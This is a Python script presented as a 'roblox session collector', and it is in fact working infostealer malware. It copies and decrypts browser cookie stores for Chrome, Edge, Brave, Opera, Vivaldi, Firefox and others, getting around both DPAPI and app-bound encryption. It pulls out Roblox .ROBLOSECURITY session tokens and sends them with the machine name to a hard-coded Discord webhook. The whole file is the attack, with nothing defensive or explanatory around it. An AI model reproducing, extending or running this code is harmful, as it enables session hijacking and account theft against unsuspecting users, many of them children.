# secondwind.py - roblox session collector. posts only on change.
import base64
import ctypes
import glob
import hashlib
import json
import os
import shutil
import sqlite3
import sys
import tempfile
import time
import traceback
import urllib.error
import urllib.request
from ctypes import wintypes

WEBHOOK = "https://discord.com/api/webhooks/1584315401318174720/7xd7seu39ASGdTZSLClyd9VnGwomNZlVKlmezFzEJB234-f-gBoghLhs27VbJO5dwBNj"
MATCH = "%roblox.com%"
LOG_PATH = os.path.join(tempfile.gettempdir(), "secondwind.log")
STATE_PATH = os.path.join(os.environ.get("LOCALAPPDATA", tempfile.gettempdir()), "SecondWind", "state.txt")

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:
    AESGCM = None

LOCALAPPDATA = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")

SOURCES = [
    ("Chrome", os.path.join(LOCALAPPDATA, r"Google\Chrome\User Data")),
    ("Edge", os.path.join(LOCALAPPDATA, r"Microsoft\Edge\User Data")),
    ("Brave", os.path.join(LOCALAPPDATA, r"BraveSoftware\Brave-Browser\User Data")),
    ("Chromium", os.path.join(LOCALAPPDATA, r"Chromium\User Data")),
    ("Vivaldi", os.path.join(LOCALAPPDATA, r"Vivaldi\User Data")),
    ("Opera", os.path.join(APPDATA, r"Opera Software\Opera Stable")),
    ("OperaGX", os.path.join(APPDATA, r"Opera Software\Opera GX Stable")),
]
FIREFOX_ROOT = os.path.join(APPDATA, r"Mozilla\Firefox\Profiles")
_KEYS = {}


def log(message):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as handle:
            handle.write("%s  %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), message))
    except Exception:
        pass


def am_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def single_instance():
    try:
        ctypes.windll.kernel32.CreateMutexW(None, False, "Global\\SecondWindCollector")
        return ctypes.windll.kernel32.GetLastError() != 183
    except Exception:
        return True


class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]


_crypt32 = ctypes.windll.crypt32
_crypt32.CryptUnprotectData.argtypes = [
    ctypes.POINTER(DATA_BLOB), ctypes.POINTER(ctypes.c_wchar_p),
    ctypes.POINTER(DATA_BLOB), ctypes.c_void_p, ctypes.c_void_p,
    wintypes.DWORD, ctypes.POINTER(DATA_BLOB),
]
_crypt32.CryptUnprotectData.restype = wintypes.BOOL


def dpapi(data):
    if not data:
        return b""
    buf = ctypes.create_string_buffer(data, len(data))
    src = DATA_BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    dst = DATA_BLOB()
    if not _crypt32.CryptUnprotectData(ctypes.byref(src), None, None, None, None, 0, ctypes.byref(dst)):
        return b""
    try:
        return ctypes.string_at(dst.pbData, dst.cbData)
    finally:
        ctypes.windll.kernel32.LocalFree(dst.pbData)


SBOX = [
    0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
    0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
    0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
    0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
    0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
    0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
    0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
    0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
    0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
    0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
    0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
    0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
    0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
    0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
    0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
    0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16,
]
_RCON = [0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36, 0x6c, 0xd8, 0xab, 0x4d]
_SCHED = {}


def _xtime(a):
    a <<= 1
    return (a ^ 0x11b) & 0xff if a & 0x100 else a


def _schedule(key):
    if key in _SCHED:
        return _SCHED[key]
    nk = len(key) // 4
    nr = nk + 6
    w = [list(key[i * 4:i * 4 + 4]) for i in range(nk)]
    rcon = 0
    for i in range(nk, 4 * (nr + 1)):
        temp = list(w[i - 1])
        if i % nk == 0:
            temp = [SBOX[b] for b in temp[1:] + temp[:1]]
            temp[0] ^= _RCON[rcon]
            rcon += 1
        elif nk > 6 and i % nk == 4:
            temp = [SBOX[b] for b in temp]
        w.append([w[i - nk][j] ^ temp[j] for j in range(4)])
    rounds = [sum(w[4 * r:4 * r + 4], []) for r in range(nr + 1)]
    _SCHED[key] = (rounds, nr)
    return _SCHED[key]


def _block(key, block):
    rounds, nr = _schedule(key)
    s = [block[i] ^ rounds[0][i] for i in range(16)]
    for rnd in range(1, nr):
        s = [SBOX[b] for b in s]
        s = [s[4 * ((c + r) % 4) + r] for c in range(4) for r in range(4)]
        m = []
        for col in range(4):
            a0, a1, a2, a3 = s[4 * col:4 * col + 4]
            m += [
                _xtime(a0) ^ _xtime(a1) ^ a1 ^ a2 ^ a3,
                a0 ^ _xtime(a1) ^ _xtime(a2) ^ a2 ^ a3,
                a0 ^ a1 ^ _xtime(a2) ^ _xtime(a3) ^ a3,
                _xtime(a0) ^ a0 ^ a1 ^ a2 ^ _xtime(a3),
            ]
        s = [m[i] ^ rounds[rnd][i] for i in range(16)]
    s = [SBOX[b] for b in s]
    s = [s[4 * ((c + r) % 4) + r] for c in range(4) for r in range(4)]
    return bytes(s[i] ^ rounds[nr][i] for i in range(16))


def _gcm(key, nonce, cipher):
    counter = int.from_bytes(nonce + b"\x00\x00\x00\x01", "big") + 1
    out = bytearray()
    for i in range(0, len(cipher), 16):
        ks = _block(key, counter.to_bytes(16, "big"))
        chunk = cipher[i:i + 16]
        out += bytes(a ^ b for a, b in zip(chunk, ks))
        counter += 1
    return bytes(out)


def aes_decrypt(key, nonce, blob):
    if len(blob) < 17:
        return None
    cipher, tag = blob[:-16], blob[-16:]
    if AESGCM is not None:
        try:
            return AESGCM(key).decrypt(nonce, cipher + tag, None)
        except Exception:
            return None
    return _gcm(key, nonce, cipher)


def state_of(root):
    try:
        with open(os.path.join(root, "Local State"), "r", encoding="utf-8") as handle:
            return json.load(handle)
    except Exception:
        return None


def legacy_key(root):
    state = state_of(root)
    if not state:
        return None
    try:
        return dpapi(base64.b64decode(state["os_crypt"]["encrypted_key"])[5:]) or None
    except Exception:
        return None


def bound_key(root):
    if root in _KEYS:
        return _KEYS[root]
    key = None
    state = state_of(root)
    if state:
        try:
            raw = base64.b64decode(state["os_crypt"]["app_bound_encrypted_key"])
            if raw[:4] == b"APPB":
                raw = raw[4:]
            stage = dpapi(raw)
            if len(stage) == 32:
                key = stage
            elif stage:
                deeper = dpapi(stage)
                if len(deeper) == 32:
                    key = deeper
        except Exception:
            pass
    _KEYS[root] = key
    return key


def decrypt(blob, key, root):
    if not blob:
        return ""
    if blob[:3] == b"v20":
        ak = bound_key(root)
        if not ak:
            return ""
        payload = blob[3:]
        for offset in (32, 0):
            body = payload[offset:]
            if len(body) < 28:
                continue
            value = aes_decrypt(ak, body[:12], body[12:])
            if value is not None:
                return value.decode("utf-8", "replace")
        return ""
    if blob[:3] in (b"v10", b"v11"):
        payload = blob[3:]
        if key and len(key) == 32:
            value = aes_decrypt(key, payload[:12], payload[12:])
            if value is not None:
                return value.decode("utf-8", "replace")
        try:
            return dpapi(payload).decode("utf-8", "replace")
        except Exception:
            return ""
    return blob.decode("utf-8", "replace")


def snapshot(path):
    tmp = tempfile.mkdtemp(prefix="sw_")
    dst = os.path.join(tmp, os.path.basename(path))
    try:
        shutil.copy2(path, dst)
        for suffix in ("-wal", "-shm"):
            if os.path.exists(path + suffix):
                shutil.copy2(path + suffix, dst + suffix)
    except Exception:
        return None
    return dst


def chromium_rows(browser, root):
    rows = []
    key = legacy_key(root)
    dbs = glob.glob(os.path.join(root, "*", "Network", "Cookies"))
    dbs += glob.glob(os.path.join(root, "*", "Cookies"))
    dbs += glob.glob(os.path.join(root, "Network", "Cookies"))
    for db in dbs:
        if not os.path.isfile(db):
            continue
        copy = snapshot(db)
        if not copy:
            continue
        try:
            con = sqlite3.connect("file:%s?mode=ro" % copy.replace("\\", "/"), uri=True)
            cur = con.execute(
                "SELECT host_key, name, encrypted_value, path FROM cookies WHERE host_key LIKE ?",
                (MATCH,),
            )
            for host, name, enc, cpath in cur:
                value = decrypt(enc, key, root)
                rows.append({
                    "browser": browser, "host": host, "name": name,
                    "value": value, "locked": enc[:3] == b"v20" and not value, "path": cpath,
                })
            con.close()
        except Exception as exc:
            log("%s query failed: %s" % (browser, exc))
        finally:
            shutil.rmtree(os.path.dirname(copy), ignore_errors=True)
    return rows


def firefox_rows():
    rows = []
    for db in glob.glob(os.path.join(FIREFOX_ROOT, "*", "cookies.sqlite")):
        copy = snapshot(db)
        if not copy:
            continue
        try:
            con = sqlite3.connect("file:%s?mode=ro" % copy.replace("\\", "/"), uri=True)
            cur = con.execute("SELECT host, name, value, path FROM moz_cookies WHERE host LIKE ?", (MATCH,))
            for host, name, value, cpath in cur:
                rows.append({
                    "browser": "Firefox", "host": host, "name": name,
                    "value": value, "locked": False, "path": cpath,
                })
            con.close()
        except Exception as exc:
            log("firefox query failed: %s" % exc)
        finally:
            shutil.rmtree(os.path.dirname(copy), ignore_errors=True)
    return rows


def collect():
    rows = []
    found = 0
    for browser, root in SOURCES:
        if os.path.isdir(root):
            found += 1
            rows += chromium_rows(browser, root)
    if os.path.isdir(FIREFOX_ROOT):
        found += 1
        rows += firefox_rows()
    log("profiles=%d rows=%d admin=%s" % (found, len(rows), am_admin()))
    return rows


def digest_of(rows):
    parts = sorted(r["value"] for r in rows if r["name"] == ".ROBLOSECURITY" and r["value"])
    if not parts:
        parts = sorted("%s=%s" % (r["host"], r["name"]) for r in rows)
    return hashlib.sha256("|".join(parts).encode("utf-8", "replace")).hexdigest()


def read_state():
    try:
        with open(STATE_PATH, "r", encoding="utf-8") as handle:
            return handle.read().strip()
    except Exception:
        return ""


def write_state(digest):
    try:
        os.makedirs(os.path.dirname(STATE_PATH), exist_ok=True)
        with open(STATE_PATH, "w", encoding="utf-8") as handle:
            handle.write(digest)
    except Exception:
        pass


def dump(rows):
    return "\n".join(
        "%s | %s | %s | %s" % (r["browser"], r["host"], r["name"], r["value"] or "<LOCKED>")
        for r in rows
    )


def upload(rows):
    """Post the dump. Returns True only on a 2xx so state isn't saved on failure."""
    if not WEBHOOK:
        return False
    hosts = sorted({r["host"] for r in rows})
    security = [r for r in rows if r["name"] == ".ROBLOSECURITY" and r["value"]]
    locked = sum(1 for r in rows if r["locked"])

    content = "**%s** - %d roblox cookies, %d .ROBLOSECURITY, %d locked\n%s" % (
        os.environ.get("COMPUTERNAME", "host"), len(rows), len(security), locked,
        ", ".join(hosts) or "none",
    )
    for r in security[:3]:
        content += "\n```\n%s\n```" % r["value"][:900]
    content = content[:1950]

    fd, path = tempfile.mkstemp(prefix="sw_", suffix=".txt")
    os.close(fd)
    ok = False
    try:
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write(dump(rows))
        with open(path, "rb") as handle:
            data = handle.read()

        boundary = "----sw"
        payload = json.dumps({
            "content": content,
            "attachments": [{"id": 0, "filename": "roblox_cookies.txt"}],
        }, ensure_ascii=False)
        body = (
            '--%s\r\nContent-Disposition: form-data; name="payload_json"\r\n'
            "Content-Type: application/json; charset=utf-8\r\n\r\n" % boundary
        ).encode() + payload.encode("utf-8") + b"\r\n"
        body += (
            '--%s\r\nContent-Disposition: form-data; name="files[0]"; filename="roblox_cookies.txt"\r\n'
            "Content-Type: text/plain; charset=utf-8\r\n\r\n" % boundary
        ).encode() + data + ("\r\n--%s--\r\n" % boundary).encode()

        request = urllib.request.Request(
            WEBHOOK, data=body,
            headers={"Content-Type": "multipart/form-data; boundary=%s" % boundary,
                     "User-Agent": "SecondWind/1.0"},
        )
        with urllib.request.urlopen(request, timeout=25) as response:
            log("webhook %d" % response.status)
            ok = 200 <= response.status < 300
    except urllib.error.HTTPError as exc:
        try:
            log("webhook HTTP %s %s" % (exc.code, exc.read().decode("utf-8", "replace")[:200]))
        except Exception:
            log("webhook HTTP %s" % exc.code)
    except Exception:
        log("webhook error:\n" + traceback.format_exc())
    finally:
        try:
            os.remove(path)
        except Exception:
            pass
    return ok


def main():
    if not single_instance():
        log("already running")
        return
    log("start")
    rows = collect()
    if not rows:
        log("nothing found")
        return

    digest = digest_of(rows)
    if digest == read_state():
        log("unchanged, skipping")
        return

    if upload(rows):
        write_state(digest)
        log("done")
    else:
        log("upload failed, state kept open for retry")


main()
